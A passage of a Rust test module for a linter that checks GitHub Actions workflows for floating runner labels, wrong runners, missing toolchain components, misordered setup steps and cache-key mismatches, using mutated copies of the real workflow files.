            p.iter().any(|m| m.contains("must run on `ubuntu-*`")),
            "{p:?}"
        );
        let p = mutated(
            DEPENDENCY_GUARD_WORKFLOW,
            "\n    dependency-guard:\n",
            "\n    guard:\n",
        );
        assert!(p.iter().any(|m| m.contains("job `guard` has no")), "{p:?}");
        assert!(
            p.iter()
                .any(|m| m.contains("`ci-job dependency-guard` has no workflow job")),
            "{p:?}"
        );
    }

    #[test]
    fn a_frontend_unit_job_without_its_entry_point_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "run: cargo xtask ci-job frontend-unit",
            "run: pnpm --dir app test",
        );
        assert!(
            p.iter().any(|m| m.contains("job `frontend-unit` must run")),
            "{p:?}"
        );
    }

    #[test]
    fn the_language_servers_action_precedes_every_suite_entry_point() {
        for (file, job) in [(CI_WORKFLOW, "test"), (COVERAGE_WORKFLOW, "coverage")] {
            let wf = parse(&real(file)).unwrap();
            let j = wf.jobs.iter().find(|j| j.id == job).unwrap();
            let entry = format!("cargo xtask ci-job {job}");
            let at = |f: &dyn Fn(&Step) -> bool| j.steps.iter().position(f);
            let servers = at(&|s| s.uses.as_deref() == Some("./.github/actions/language-servers"))
                .unwrap_or_else(|| panic!("{file} {job}: no language-servers step"));
            let checks = at(&|s| s.run.as_deref() == Some(entry.as_str())).unwrap();
            assert!(servers < checks, "{file} {job}");
        }
    }

    #[test]
    fn setup_after_the_entry_point_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "              run: cargo xtask ci-job test\n",
            "              run: cargo xtask ci-job test\n\n            - name: Late servers\n              \
             uses: ./.github/actions/language-servers\n\n            - name: Install late\n              \
             run: echo hi\n",
        );
        for what in [
            "setup `./.github/actions/language-servers`",
            "setup `Install late`",
        ] {
            assert!(p.iter().any(|m| m.contains(what)), "{what}: {p:?}");
        }
    }

    #[test]
    fn a_job_whose_toolchain_omits_a_component_it_runs_is_red() {
        let p = mutated(CI_WORKFLOW, "                  components: clippy\n", "");
        assert!(
            p.iter()
                .any(|m| m.contains("job `tauri-suites` runs `clippy`")),
            "{p:?}"
        );
        let p = mutated(
            CI_WORKFLOW,
            "components: rustfmt, clippy",
            "components: clippy",
        );
        assert!(
            p.iter().any(|m| m.contains("job `lint` runs `rustfmt`")),
            "{p:?}"
        );
    }

    #[test]
    fn a_job_on_the_wrong_runner_is_red() {
        // The macOS line as the workflow pins it now, so a new pin moves the
        // mutation with it rather than leaving it nothing to mutate.
        let src = real(CI_WORKFLOW);
        let pinned: Vec<&str> = src
            .lines()
            .filter(|l| l.trim_start().starts_with("runs-on: macos-"))
            .collect();
        assert_eq!(pinned.len(), 1, "one macOS job expected: {pinned:?}");
        let line = pinned[0];
        let p = mutated(
            CI_WORKFLOW,
            &format!("{line}\n"),
            &format!("{}\n", line.replacen("macos-", "ubuntu-", 1)),
        );
        assert!(
            p.iter()
                .any(|m| m.contains("`tauri-suites` must run on `macos-*`")),
            "{p:?}"
        );
    }

    /// Every workflow file, as (published path, text).
    fn every_workflow() -> Vec<(String, String)> {
        let root = crate::workspace_root().unwrap();
        action_pins::workflow_files(&root)
            .unwrap()
            .into_iter()
            .map(|p| {
                let file = p
                    .strip_prefix(&root)
                    .unwrap()
                    .to_string_lossy()
                    .replace('\\', "/");
                (file, std::fs::read_to_string(&p).unwrap())
            })
            .collect()
    }

    fn label_problems(file: &str, src: &str) -> Vec<String> {
        runner_label_problems(file, &parse(src).unwrap(), !action_pins::publishes(file))
    }

    /// Each label line of every workflow — a job's `runs-on:` or a matrix's `os:` entry — swapped
    /// in turn for each floating label, is red naming that job and that label. The real files
    /// carry none.
    #[test]
    fn a_floating_label_in_any_job_of_any_workflow_is_red() {
        let mut mutated_lines = 0;
        for (file, src) in every_workflow() {
            assert_eq!(label_problems(&file, &src), Vec::<String>::new(), "{file}");
            let lines: Vec<&str> = src.lines().collect();
            for (i, line) in lines.iter().enumerate() {
                let t = line.trim_start();
                let Some(key) = ["runs-on: ", "- os: "]
                    .into_iter()
                    .find(|k| t.starts_with(k) && !t.contains("${{"))
                else {
                    continue;
                };
                for floating in ["ubuntu-latest", "macos-latest", "windows-latest"] {
                    let indent = &line[..line.len() - t.len()];
                    let mut m = lines.clone();
                    let new = format!("{indent}{key}{floating}");
                    m[i] = &new;
                    let msrc = m.join("\n");
                    let wf = parse(&msrc).unwrap();
                    let job = wf
                        .jobs
                        .iter()
                        .find(|j| runner_labels(j).unwrap().iter().any(|l| l == floating))
                        .unwrap_or_else(|| panic!("{file}:{}: no job took the label", i + 1));
                    let p = label_problems(&file, &msrc);
                    assert!(
                        p.iter().any(|m| m.contains(&format!(
                            "job `{}` runs on `{floating}`, a floating label",
                            job.id
                        ))),
                        "{file}:{}: {p:?}",
                        i + 1
                    );
                    mutated_lines += 1;
                }
            }
        }
        // ci.yml's eight jobs, cache-warm's, release's matrices: a parser that found no label
        // lines would pass the loop above by testing nothing.
        assert!(
            mutated_lines >= 3 * 20,
            "only {mutated_lines} mutations ran"
        );
    }

    /// The whole check, not just the rule: the cache-warm workflow and a publishing workflow,
    /// which `problems` skips, are both read.
    #[test]
    fn a_floating_label_in_cache_warm_or_release_is_red_through_the_scan() {
        for (file, from, to, job) in [
            (
                ci_job::CACHE_WARM_WORKFLOW,
                "runs-on: ubuntu-24.04",
                "runs-on: ubuntu-latest",
                "cache-warm",
            ),
            (
                ci_job::RELEASE_WORKFLOW,
                "- os: windows-2025",
                "- os: windows-latest",
                "cli",
            ),
            (
                ci_job::RELEASE_WORKFLOW,
                "runs-on: ubuntu-24.04",
                "runs-on: ubuntu-latest",
                "publish-cli",
            ),
        ] {
            let src = real(file);
            assert!(src.contains(from), "{file}: anchor `{from}` absent");
            let d = tree_with(&[(file, &src.replacen(from, to, 1))]);
            for f in ["app/package.json", "app/tests/e2e-bins.ts"] {
                std::fs::create_dir_all(d.path().join(f).parent().unwrap()).unwrap();
                std::fs::copy(crate::workspace_root().unwrap().join(f), d.path().join(f)).unwrap();
            }
            let p = scan(d.path()).unwrap();
            assert!(
                p.iter().any(|m| m.starts_with(file)
                    && m.contains(&format!("job `{job}` runs on `"))
                    && m.contains("a floating label")),
                "{file}: {p:?}"
            );
        }
    }

    #[test]
    fn every_spelling_of_a_floating_label_is_red() {
        for runs_on in [
            "\"ubuntu-latest\"",
            "'ubuntu-latest' # pinned, honest",
            "ubuntu-latest # a comment",
            "Ubuntu-Latest",
            "[self-hosted, ubuntu-latest]",
        ] {
            let src = format!("on: push\njobs:\n    a:\n        runs-on: {runs_on}\n");
            let p = label_problems("f.yml", &src);
            assert!(
                p.iter()
                    .any(|m| m.contains("job `a` runs on `") && m.contains("floating label")),
                "{runs_on}: {p:?}"
            );
        }
        let matrix = "on: push\njobs:\n    a:\n        strategy:\n            matrix:\n                \
                      os: [ubuntu-24.04, macos-latest]\n        runs-on: ${{ matrix.os }}\n";
        let p = label_problems("f.yml", matrix);
        assert!(p.iter().any(|m| m.contains("`macos-latest`")), "{p:?}");
    }

    /// A label this check cannot resolve is red, never read as exact.
    #[test]
    fn a_runs_on_this_check_cannot_resolve_is_red() {
        let src = real(ci_job::RELEASE_WORKFLOW);
        let anchor = "runs-on: ${{ matrix.os }}";
        assert!(src.contains(anchor));
        for (to, needle) in [
            (
                "runs-on: ${{ fromJSON(inputs.runners) }}",
                "from an expression this check cannot resolve",
            ),
            (
                "runs-on: ${{ matrix.runner }}",
                "which its matrix never sets",
            ),
        ] {
            let p = label_problems(ci_job::RELEASE_WORKFLOW, &src.replacen(anchor, to, 1));
            assert!(
                p.iter()
                    .any(|m| m.contains("job `cli` builds `runs-on") && m.contains(needle)),
                "{to}: {p:?}"
            );
        }
        let block = "on: push\njobs:\n    a:\n        runs-on:\n            group: big\n";
        let p = label_problems("f.yml", block);
        assert!(p.iter().any(|m| m.contains("block `runs-on:`")), "{p:?}");
    }

    /// act maps one Linux label; a job on another one never runs on the image act was given.
    #[test]
    fn a_linux_label_act_does_not_map_is_red_where_act_reads() {
        let src = real(CI_WORKFLOW).replacen("runs-on: ubuntu-24.04", "runs-on: ubuntu-22.04", 1);
        let p = label_problems(CI_WORKFLOW, &src);
        assert!(
            p.iter()
                .any(|m| m.contains("job `changes` runs on `ubuntu-22.04`, but act maps only")),
            "{p:?}"
        );
        // A publishing workflow is not act's, so its Linux label is its own choice.
        let src = real(ci_job::RELEASE_WORKFLOW).replacen(
            "runs-on: ubuntu-24.04",
            "runs-on: ubuntu-22.04",
            1,
        );
        assert_eq!(
            label_problems(ci_job::RELEASE_WORKFLOW, &src),
            Vec::<String>::new()
        );
    }

    /// rust-cache's key holds the runner's OS and architecture, not its image.
    #[test]
    fn a_cache_warm_on_another_image_than_its_restorers_is_red() {
        let (ci, warm) = (real(CI_WORKFLOW), real(ci_job::CACHE_WARM_WORKFLOW));
        assert_eq!(cache_warm_problems(&ci, &warm), Vec::<String>::new());
        let warm = warm.replacen("runs-on: ubuntu-24.04", "runs-on: ubuntu-26.04", 1);
        let p = cache_warm_problems(&ci, &warm);
        for id in WARM_CACHE_JOBS {
            assert!(
                p.iter()
                    .any(|m| m.contains(&format!("ci.yml's {id} job runs on"))
                        && m.contains("the cache key does not hold the image")),
                "{id}: {p:?}"
            );
        }
    }

    #[test]
    fn a_local_action_that_checks_or_is_missing_is_red() {
        let ok = "runs:\n    using: composite\n    steps:\n        - run: npm i -g x\n";
        assert!(local_action_problems("f", "./a", Some(ok)).is_empty());
        let sneaky = format!("{ok}        - run: cargo xtask foundation\n");
        assert!(
            local_action_problems("f", "./a", Some(&sneaky))
                .iter()
                .any(|m| m.contains("calls xtask"))
        );
        assert!(!local_action_problems("f", "./a", Some("runs:\n    using: node20\n")).is_empty());
        assert!(
            local_action_problems("f", "./a", None)
                .iter()
                .any(|m| m.contains("names no"))
        );
    }

    #[test]
    fn parser_reads_block_and_inline_runs_and_needs_forms() {
        let wf = parse(
            "on:\n  push:\njobs:\n  a:\n    needs: [x, \"y\"]\n    steps:\n      - name: one\n        \
             run: |\n          echo hi\n\n          echo there\n      # comment\n      - uses: foo@v1\n        \
             with:\n          k: v\n      - run: 'inline'\n  b:\n    needs:\n      - a\n    if: ${{ x }}\n",
        )
        .unwrap();
        assert_eq!(wf.jobs.len(), 2);
        assert_eq!(wf.jobs[0].needs, ["x", "y"]);
        assert_eq!(wf.jobs[0].steps.len(), 3);
        assert_eq!(
            wf.jobs[0].steps[0].run.as_deref(),
            Some("echo hi\n\necho there")
        );
        assert_eq!(wf.jobs[0].steps[1].run, None);
        assert_eq!(wf.jobs[0].steps[2].run.as_deref(), Some("inline"));
        assert_eq!(wf.jobs[1].needs, ["a"]);
        assert_eq!(wf.jobs[1].if_expr.as_deref(), Some("${{ x }}"));
    }

    #[test]
    fn parser_refuses_what_it_does_not_understand() {
        assert!(parse("jobs:\n  a:\n    steps:\n      - run: x\n     bad: y\n").is_err());
        assert!(parse("jobs:\n\ta:\n").is_err());
    }
}
